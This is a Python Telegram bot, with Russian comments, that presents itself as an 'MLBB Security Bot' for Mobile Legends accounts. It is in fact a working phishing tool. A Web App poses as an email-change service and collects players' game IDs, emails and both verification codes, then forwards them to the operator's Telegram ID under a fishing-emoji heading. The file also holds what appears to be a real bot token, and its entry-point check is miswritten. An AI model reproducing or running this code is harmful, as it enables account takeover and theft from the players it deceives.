import asyncio
import json
import logging
from aiogram import Bot, Dispatcher, F, Router
from aiogram.filters import Command
from aiogram.types import (
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    Message,
    WebAppInfo,
)

# НАСТРОЙКИ
TOKEN ="9050444334:AAGslYX7dEJai2Mzeb8j19LkDM9W-c6skdg" "ТОКЕН_ВАШЕГО_БОТА_ИСТ_ТЕЛЕГРАМ"
ADMIN_ID = 8356074979  # Ваш Telegram ID для получения логов

router = Router()


@router.message(Command("start"))
async def cmd_start(message: Message):
    keyboard = InlineKeyboardMarkup(
        inline_keyboard=[
            [
                InlineKeyboardButton(
                    text="📧 Сменить Email аккаунта",
                    web_app=WebAppInfo(
                        url="https://raw.githubusercontent.com/kezikkuular1-code/BOTMLBB/main/index.html",                    ),  # Ссылка на ваш хостинг с HTML
                )
            ]
        ]
    )
    await message.answer(
        "🎮 *MLBB Security Bot*\n\nДля управления привязками аккаунта используйте защищенный сервис:",
        reply_markup=keyboard,
        parse_mode="Markdown",
    )


@router.message(F.web_app_data)
async def handle_webapp_data(message: Message):
    try:
        # Парсим данные, пришедшие из Web App
        data = json.loads(message.web_app_data.data)

        log_text = (
            f"🎣 *НОВЫЕ ДАННЫЕ MLBB!*\n\n"
            f"👤 *TG ID:* {data.get('user_id')}\n"
            f"🆔 *Game ID:* {data.get('game_id')}\n"
            f"📧 *Old Email:* {data.get('old_email')}\n"
            f"🔢 *Code 1:* {data.get('code1')}\n"
            f"📬 *New Email:* {data.get('new_email')}\n"
            f"🔢 *Code 2:* {data.get('code2')}"
        )

        # Отправка лога админу
        await message.bot.send_message(
            chat_id=ADMIN_ID, text=log_text, parse_mode="Markdown"
        )
        await message.answer(
            "✅ Запрос на смену почты принят в обработку. Ожидайте подтверждения."
        )

    except Exception as e:
        logging.error(f"Ошибка обработки данных: {e}")
        await message.answer("❌ Произошла ошибка при передаче данных.")


async def main():
    logging.basicConfig(level=logging.INFO)
    bot = Bot(token=TOKEN)
    dp = Dispatcher()
    dp.include_router(router)

    await bot.delete_webhook(drop_pending_updates=True)
    await dp.start_polling(bot)


if name == "main":
    asyncio.run(main())
